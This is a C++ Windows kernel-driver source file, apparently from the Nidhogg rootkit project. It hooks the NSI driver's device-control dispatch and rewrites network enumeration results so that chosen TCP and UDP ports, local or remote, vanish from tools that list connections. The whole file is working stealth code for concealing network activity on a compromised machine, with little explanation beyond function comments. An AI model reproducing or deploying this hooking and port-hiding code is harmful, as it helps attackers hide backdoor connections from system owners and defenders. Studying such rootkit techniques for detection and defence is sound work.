#include "pch.h"
#include "NetworkHandler.h"

/*
* Description:
* NetworkHandler initializes hidden-port lists and the NSI hook state.
*
* Parameters:
* There are no parameters.
*
* Returns:
* There is no return value.
*/
_IRQL_requires_max_(APC_LEVEL)
NetworkHandler::NetworkHandler() {
	callbackActivated = false;
	originalNsiDispatchAddress = NULL;
	hookedDriverObject = nullptr;
	hookLock.Init();

	if (!InitializeList(&hiddenTcpPorts))
		ExRaiseStatus(STATUS_INSUFFICIENT_RESOURCES);

	if (!InitializeList(&hiddenUdpPorts)) {
		FreeVirtualMemory(hiddenTcpPorts.Items);
		ExRaiseStatus(STATUS_INSUFFICIENT_RESOURCES);
	}
}

_IRQL_requires_same_
_IRQL_requires_(PASSIVE_LEVEL)
NetworkHandler::~NetworkHandler() {
	NTSTATUS status = StopHook();
	if (!NT_SUCCESS(status))
		NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove NSI hook: (0x%08X).\n", status);
	rundown.Complete();
	ClearHiddenPortsList(PortType::All);
	FreeVirtualMemory(hiddenTcpPorts.Items);
	FreeVirtualMemory(hiddenUdpPorts.Items);
}

_IRQL_requires_max_(DISPATCH_LEVEL)
bool NetworkHandler::AcquireRundown() {
	return rundown.Acquire();
}

_IRQL_requires_max_(DISPATCH_LEVEL)
void NetworkHandler::ReleaseRundown() {
	rundown.Release();
}

/*
* Description:
* InstallNsiHook is responsible to hook Nsi's device io control handler.
*
* Parameters:
* @remove [_In_ bool] -- Whether to install or remove the hook.
*
* Returns:
* @status [NTSTATUS]  -- Whether installed or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS NetworkHandler::InstallNsiHook(_In_ bool remove) {
	UNICODE_STRING driverName;
	PDRIVER_OBJECT driverObject = nullptr;
	NTSTATUS status = STATUS_SUCCESS;

	if (remove) {
		if (!hookedDriverObject) return STATUS_INVALID_DEVICE_STATE;
		driverObject = hookedDriverObject;
	}
	else {
		RtlInitUnicodeString(&driverName, NSI_DRIVER_NAME);
		status = ObReferenceObjectByName(&driverName,
		OBJ_CASE_INSENSITIVE, 
		NULL, 
		0, 
		*IoDriverObjectType, 
		KernelMode, 
		NULL, 
		reinterpret_cast<PVOID*>(&driverObject));
		if (!NT_SUCCESS(status)) return status;
	}
	LONG64* deviceControlAddress = reinterpret_cast<LONG64*>(&driverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL]);

	if (!remove) {
		rundown.Reinit();
		originalNsiDispatchAddress = reinterpret_cast<PVOID>(InterlockedExchange64(deviceControlAddress,
			reinterpret_cast<LONG64>(HookedNsiDispatch)));
		hookedDriverObject = driverObject;
		callbackActivated = true;
	}
	else {
		InterlockedExchange64(deviceControlAddress, reinterpret_cast<LONG64>(originalNsiDispatchAddress));
		callbackActivated = false;
		rundown.Complete();
		originalNsiDispatchAddress = nullptr;
		hookedDriverObject = nullptr;
		ObDereferenceObject(driverObject);
	}

	return status;
}

/*
* Description: Remove the NSI hook while holding the hook state lock.
* Parameters: There are no parameters.
* Returns: NTSTATUS from hook removal, or STATUS_SUCCESS if inactive.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS NetworkHandler::StopHook() {
	AutoLock lock(hookLock);
	return callbackActivated ? InstallNsiHook(true) : STATUS_SUCCESS;
}

/*
* Description:
* FindHiddenPort is responsible for searching if a port exists in the hidden ports list.
*
* Parameters:
* @port   [_In_ HiddenPort&] -- Port to find.
*
* Returns:
* @bool						 -- Whether found or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool NetworkHandler::FindHiddenPort(_In_ HiddenPort& port) const {
	auto finder = [](_In_ const HiddenPort* entry, _In_ HiddenPort& other) -> bool {
		return entry->Port == other.Port && entry->Remote == other.Remote;
	};

	switch (port.Type) {
	case PortType::TCP: {
		return FindListEntry<HiddenPorts, HiddenPort, HiddenPort&>(hiddenTcpPorts, port, finder);
		break;
	}
	case PortType::UDP: {
		return FindListEntry<HiddenPorts, HiddenPort, HiddenPort&>(hiddenUdpPorts, port, finder);
		break;
	}
	}
	return false;
}

/*
* Description:
* AddHiddenPort is responsible for adding a port to the hidden ports list.
*
* Parameters:
* @port   [_In_ HiddenPort&] -- Port to add.
*
* Returns:
* @bool						 -- Whether successfully added or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool NetworkHandler::AddHiddenPort(_In_ HiddenPort& port) {
	if (!port.Port || (port.Type != PortType::TCP && port.Type != PortType::UDP))
		return false;
	AutoLock hookGuard(hookLock);
	if (FindHiddenPort(port))
		return false;
	HiddenPort* newEntry = AllocateMemory<HiddenPort*>(sizeof(HiddenPort));

	if (!newEntry)
		return false;
	newEntry->Port = port.Port;
	newEntry->Type = port.Type;
	newEntry->Remote = port.Remote;

	if (!callbackActivated) {
		NTSTATUS status = InstallNsiHook();

		if (!NT_SUCCESS(status)) {
			FreeVirtualMemory(newEntry);
			return false;
		}
	}

	switch (port.Type) {
		case PortType::TCP: {
			AddEntry<HiddenPorts, HiddenPort>(&hiddenTcpPorts, newEntry);
			break;
		}
		case PortType::UDP: {
			AddEntry<HiddenPorts, HiddenPort>(&hiddenUdpPorts, newEntry);
			break;
		}
	}
	return true;
}

/*
* Description:
* RemoveHiddenPort is responsible for removing a port from the hidden ports list.
*
* Parameters:
* @port   [_In_ HiddenPort&] -- Port to remove.
*
* Returns:
* @bool						 -- Whether successfully removed or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool NetworkHandler::RemoveHiddenPort(_In_ HiddenPort& port) {
	AutoLock hookGuard(hookLock);
	bool removed = false;

	auto finder = [](_In_ const HiddenPort* entry, _In_ HiddenPort& other) -> bool {
		return entry->Port == other.Port && entry->Remote == other.Remote;
	};

	switch (port.Type) {
	case PortType::TCP: {
		HiddenPort* entry = FindListEntry<HiddenPorts, HiddenPort, HiddenPort&>(hiddenTcpPorts, port, finder);

		if (!entry)
			return false;
		removed = RemoveListEntry<HiddenPorts, HiddenPort>(&hiddenTcpPorts, entry);
		break;
	}
	case PortType::UDP: {
		HiddenPort* entry = FindListEntry<HiddenPorts, HiddenPort, HiddenPort&>(hiddenUdpPorts, port, finder);

		if (!entry)
			return false;
		removed = RemoveListEntry<HiddenPorts, HiddenPort>(&hiddenUdpPorts, entry);
		break;
	}
	default:
		return false;
	}

	if (removed) {
		if (hiddenTcpPorts.Count == 0 && hiddenUdpPorts.Count == 0 && callbackActivated) {
			NTSTATUS status = InstallNsiHook(true);

			if (!NT_SUCCESS(status))
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove NSI hook: (0x%08X).\n", status);
			else
				callbackActivated = false;
		}
	}
	return true;
}

/*
* Description:
* ClearHiddenPortsList is responsible for clearing the hidden ports list.
*
* Parameters:
* @portType   [_In_ PortType] -- Type of ports to clear (TCP, UDP or All).
*
* Returns:
* There is no return value.
*/
_IRQL_requires_max_(APC_LEVEL)
void NetworkHandler::ClearHiddenPortsList(_In_ PortType portType) {
	AutoLock hookGuard(hookLock);
	switch (portType) {
	case PortType::TCP:
		ClearList<HiddenPorts, HiddenPort>(&hiddenTcpPorts);
		if (hiddenTcpPorts.Count == 0 && hiddenUdpPorts.Count == 0 && callbackActivated) {
			NTSTATUS status = InstallNsiHook(true);

			if (!NT_SUCCESS(status))
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove NSI hook: (0x%08X).\n", status);
			else
				callbackActivated = false;
		}
		break;
	case PortType::UDP:
		ClearList<HiddenPorts, HiddenPort>(&hiddenUdpPorts);
		if (hiddenTcpPorts.Count == 0 && hiddenUdpPorts.Count == 0 && callbackActivated) {
			NTSTATUS status = InstallNsiHook(true);

			if (!NT_SUCCESS(status))
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove NSI hook: (0x%08X).\n", status);
			else
				callbackActivated = false;
		}
		break;
	case PortType::All:
		ClearList<HiddenPorts, HiddenPort>(&hiddenTcpPorts);
		ClearList<HiddenPorts, HiddenPort>(&hiddenUdpPorts);

		if (callbackActivated) {
			NTSTATUS status = InstallNsiHook(true);

			if (!NT_SUCCESS(status))
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove NSI hook: (0x%08X).\n", status);
		}
		break;
	}
}

/*
* Description:
* ListHiddenPorts is responsible for getting the hidden ports.
*
* Parameters:
* @outputHiddenPorts   [OutputHiddenPorts*] -- List of hidden ports to fill.
*
* Returns:
* There is no return value.
*/
_IRQL_requires_max_(APC_LEVEL)
bool NetworkHandler::ListHiddenPorts(_Inout_ IoctlHiddenPorts* hiddenPorts, _In_ KPROCESSOR_MODE outputMode) const {
	PLIST_ENTRY currentEntry = nullptr;
	SIZE_T count = 0;
	const HiddenPorts* hiddenPortsList = nullptr;

	if (!hiddenPorts)
		return false;

	switch (hiddenPorts->Type) {
		case PortType::TCP:
			hiddenPortsList = &hiddenTcpPorts;
			break;
		case PortType::UDP:
			hiddenPortsList = &hiddenUdpPorts;
			break;
		default:
			return false;
	}
	AutoLock locker(const_cast<PushLock&>(hiddenPortsList->Lock));

	if (hiddenPortsList->Count == 0) {
		hiddenPorts->Count = 0;
		return true;
	}
	if (hiddenPorts->Count != hiddenPortsList->Count) {
		hiddenPorts->Count = hiddenPortsList->Count;
		return true;
	}
	MemoryGuard guard(hiddenPorts->Ports, static_cast<ULONG>(sizeof(IoctlHiddenPortEntry) * hiddenPortsList->Count), outputMode);

	if (!guard.IsValid())
		return false;

	currentEntry = hiddenPortsList->Items;

	while (currentEntry->Flink != hiddenPortsList->Items && count < hiddenPortsList->Count) {
		currentEntry = currentEntry->Flink;
		HiddenPort* item = CONTAINING_RECORD(currentEntry, HiddenPort, Entry);

		if (item) {
			IoctlHiddenPortEntry output{};
			output.Port = item->Port;
			output.Remote = item->Remote;
			if (!NT_SUCCESS(WriteProcessMemory(&output, PsGetCurrentProcess(),
				&hiddenPorts->Ports[count], sizeof(output), KernelMode, false, false)))
				return false;
		}
		count++;
	}
	return true;
}

/*
* Description:
* HidePort is responsible to hide a port from the Nsi entries.
* 
* Parameters:
* @entries		  [_Inout_ PVOID]			   -- Pointer to the entries.
* @nsiParameter	  [_In_ PNSI_PARAM]			   -- Pointer to the Nsi parameters.
* @statusEntries  [_Inout_ PNSI_STATUS_ENTRY]  -- Pointer to the status entries.
* @processEntries [_Inout_ PNSI_PROCESS_ENTRY] -- Pointer to the process entries.
* @index		  [_In_ SIZE_T]				   -- Index of the entry to hide.
* @mode			  [_In_ MODE]				   -- The mode of the caller (UserMode or KernelMode).
* 
* Returns:
* @status		  [NTSTATUS]				   -- Whether successfully hidden or not.
*/
_IRQL_requires_max_(APC_LEVEL)
NTSTATUS HidePort(_Inout_ PVOID entries, 
	_In_ PNSI_PARAM nsiParameter, 
	_Inout_ PNSI_STATUS_ENTRY statusEntries,
	_Inout_ PNSI_PROCESS_ENTRY processEntries, 
	_In_ SIZE_T index) {
	NTSTATUS status = STATUS_SUCCESS;
	PUCHAR pEntries = static_cast<PUCHAR>(entries);

	if (index + 1 >= nsiParameter->Count) {
		__try {
			RtlSecureZeroMemory(pEntries + (index * nsiParameter->EntrySize), nsiParameter->EntrySize);

			if (statusEntries)
				RtlSecureZeroMemory(&statusEntries[index], sizeof(NSI_STATUS_ENTRY));

			if (processEntries)
				RtlSecureZeroMemory(&processEntries[index], nsiParameter->ProcessEntrySize);
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			return GetExceptionCode();
		}
	}
	else {
		SIZE_T bytesToMove = (nsiParameter->Count - (index + 1)) * nsiParameter->EntrySize;
		errno_t err = memmove_s(pEntries + index * nsiParameter->EntrySize,
			bytesToMove,
			pEntries + (index + 1) * nsiParameter->EntrySize,
			bytesToMove);

		if (err != 0) {
			status = STATUS_UNSUCCESSFUL;
			return status;
		}

		if (statusEntries) {
			SIZE_T bytesToMoveStatus = (nsiParameter->Count - (index + 1)) * sizeof(NSI_STATUS_ENTRY);
			err = memmove_s(&statusEntries[index],
				bytesToMoveStatus,
				&statusEntries[index + 1],
				bytesToMoveStatus);

			if (err != 0)
				return STATUS_UNSUCCESSFUL;
		}

		if (processEntries) {
			SIZE_T bytesToMoveProcess = (nsiParameter->Count - (index + 1)) * nsiParameter->ProcessEntrySize;
			err = memmove_s(&processEntries[index],
				bytesToMoveProcess,
				&processEntries[index + 1],
				bytesToMoveProcess);

			if (err != 0)
				return STATUS_UNSUCCESSFUL;
		}
	}
	nsiParameter->Count--;
	return status;
}

/*
* Description:
* NsiIrpComplete is responsible to handle IRP completion for the hooked Nsi dispatch function.
*
* Parameters:
* @deviceObject [_Inout_ PDEVICE_OBJECT] -- Driver device object.
* @irp			[_Inout_ PIRP]			 -- Pointer to the Irp.
* @irpContext	[_Inout_ PVOID]			 -- Irp context.
*
* Returns:
* @status		[NTSTATUS]				 -- Depends on the status of the previous function.
*/
_IRQL_requires_max_(APC_LEVEL)
_IRQL_requires_same_
NTSTATUS NsiIrpComplete(_Inout_ PDEVICE_OBJECT deviceObject, _Inout_ PIRP irp, _Inout_ PVOID irpContext) {
	MODE addressMode = UserMode;
	MemoryGuard guard = MemoryGuard();
	HookedCompletionRoutine* context = static_cast<HookedCompletionRoutine*>(irpContext);

	if (NT_SUCCESS(irp->IoStatus.Status)) {
		do {
			PNSI_PARAM nsiParameter = static_cast<PNSI_PARAM>(irp->UserBuffer);

			if (!nsiParameter || (!IsValidKmMemory(reinterpret_cast<ULONGLONG>(nsiParameter)) &&
				!NT_SUCCESS(ProbeAddress(nsiParameter, sizeof(PNSI_PARAM), __alignof(PNSI_PARAM))))) [[ unlikely ]] {
				break;
			}

			if (nsiParameter->Entries && nsiParameter->EntrySize > 0) {
				HiddenPort hiddenPort{};
				PNSI_TABLE_TCP_ENTRY tcpEntries = static_cast<PNSI_TABLE_TCP_ENTRY>(nsiParameter->Entries);
				PNSI_UDP_ENTRY udpEntries = static_cast<PNSI_UDP_ENTRY>(nsiParameter->Entries);
				PNSI_STATUS_ENTRY statusEntries = static_cast<PNSI_STATUS_ENTRY>(nsiParameter->StatusEntries);
				PNSI_PROCESS_ENTRY processEntries = static_cast<PNSI_PROCESS_ENTRY>(nsiParameter->ProcessEntries);

				for (SIZE_T i = 0; i < nsiParameter->Count; i++) {
					if (nsiParameter->Type == COMUNICATION_TYPE::TCP) {
						// Edge case of somehow the entries list is empty or invalid address of entry.
						if (!tcpEntries) [[ unlikely ]]
							continue;
						addressMode = IsValidKmMemory(reinterpret_cast<ULONGLONG>(&tcpEntries[i])) ?
							KernelMode : 
							UserMode;
						guard.GuardMemory(&tcpEntries[i], 
							sizeof(NSI_TABLE_TCP_ENTRY), 
							static_cast<KPROCESSOR_MODE>(addressMode));

						if (!guard.IsValid()) [[ unlikely ]]
							continue;

						__try {
							hiddenPort.Port = htohs(tcpEntries[i].Local.Port);
							hiddenPort.Type = PortType::TCP;
							hiddenPort.Remote = false;

							if (NidhoggNetworkHandler->FindHiddenPort(hiddenPort)) {
								guard.UnguardMemory();

								if (!NT_SUCCESS(HidePort(tcpEntries,
									nsiParameter,
									statusEntries,
									processEntries,
									i))) {
									break;
								}
								--i;
								continue;
							}

							hiddenPort.Port = htohs(tcpEntries[i].Remote.Port);
							hiddenPort.Type = PortType::TCP;
							hiddenPort.Remote = true;

							if (NidhoggNetworkHandler->FindHiddenPort(hiddenPort)) {
								guard.UnguardMemory();

								if (!NT_SUCCESS(HidePort(tcpEntries,
									nsiParameter,
									statusEntries,
									processEntries,
									i))) {
									break;
								}
								--i;
								continue;
							}
						}
						__except (EXCEPTION_EXECUTE_HANDLER) {}
					}
					else if (nsiParameter->Type == COMUNICATION_TYPE::UDP) {
						// Edge case of somehow the entries list is empty or invalid address of entry.
						if (!udpEntries) [[ unlikely ]]
							continue;

						addressMode = IsValidKmMemory(reinterpret_cast<ULONGLONG>(&udpEntries[i])) ?
							KernelMode : 
							UserMode;
						guard.GuardMemory(&udpEntries[i], 
							sizeof(NSI_UDP_ENTRY), 
							static_cast<KPROCESSOR_MODE>(addressMode));

						if (!guard.IsValid()) [[ unlikely ]]
							continue;

						__try {
							hiddenPort.Port = htohs(udpEntries[i].Port);
							hiddenPort.Type = PortType::UDP;

							if (NidhoggNetworkHandler->FindHiddenPort(hiddenPort)) {
								guard.UnguardMemory();

								if (!NT_SUCCESS(HidePort(udpEntries,
									nsiParameter,
									statusEntries,
									processEntries,
									i))) {
									break;
								}
								--i;
								continue;
							}
						}
						__except (EXCEPTION_EXECUTE_HANDLER) { }
					}
					guard.UnguardMemory();
				}

			}
		} while (false);
	}
	
	if (context->OriginalCompletionRoutine) {
		PIO_COMPLETION_ROUTINE originalRoutine = context->OriginalCompletionRoutine;
		PVOID originalContext = context->OriginalContext;
		NetworkHandler* handler = context->Handler;

		FreeVirtualMemory(irpContext);
		if (handler)
			handler->ReleaseRundown();
		return originalRoutine(deviceObject, irp, originalContext);
	}
	
	if (context->Handler)
		context->Handler->ReleaseRundown();
	FreeVirtualMemory(irpContext);
	return STATUS_SUCCESS;
}

/*
* Description:
* HookedNsiDispatch is responsible to handle IOCTLs for Nsi.
*
* Parameters:
* @deviceObject [_Inout_ PDEVICE_OBJECT] -- Driver device object.
* @irp			[_Inout_ PIRP]			 -- Pointer to the Irp.
*
* Returns:
* @status		[NTSTATUS]				 -- Whether the operation was successful or not.
*/
_IRQL_requires_max_(DISPATCH_LEVEL)
_IRQL_requires_same_
NTSTATUS HookedNsiDispatch(_Inout_ PDEVICE_OBJECT deviceObject, _Inout_ PIRP irp) {
	auto stack = IoGetCurrentIrpStackLocation(irp);
	NetworkHandler* handler = NidhoggNetworkHandler;

	if (!handler)
		return STATUS_DELETE_PENDING;
	PDRIVER_DISPATCH originalCallback = static_cast<PDRIVER_DISPATCH>(handler->GetOriginalCallback());

	if (!handler->AcquireRundown())
		return originalCallback ? originalCallback(deviceObject, irp) : STATUS_DELETE_PENDING;

	if (!originalCallback) {
		handler->ReleaseRundown();
		return STATUS_DELETE_PENDING;
	}

	if (stack->Parameters.DeviceIoControl.IoControlCode == IOCTL_NSI_ENUMERATE_OBJECTS_ALL_PARAMETERS) {
		HookedCompletionRoutine* context = AllocateMemory<HookedCompletionRoutine*>(sizeof(HookedCompletionRoutine), false);

		if (context) {
			context->OriginalCompletionRoutine = stack->CompletionRoutine;
			context->OriginalContext = stack->Context;
			context->Handler = handler;
			stack->Context = context;
			stack->CompletionRoutine = NsiIrpComplete;
			stack->Control |= SL_INVOKE_ON_SUCCESS;
			return originalCallback(deviceObject, irp);
		}
	}

	NTSTATUS status = originalCallback(deviceObject, irp);
	handler->ReleaseRundown();
	return status;
}
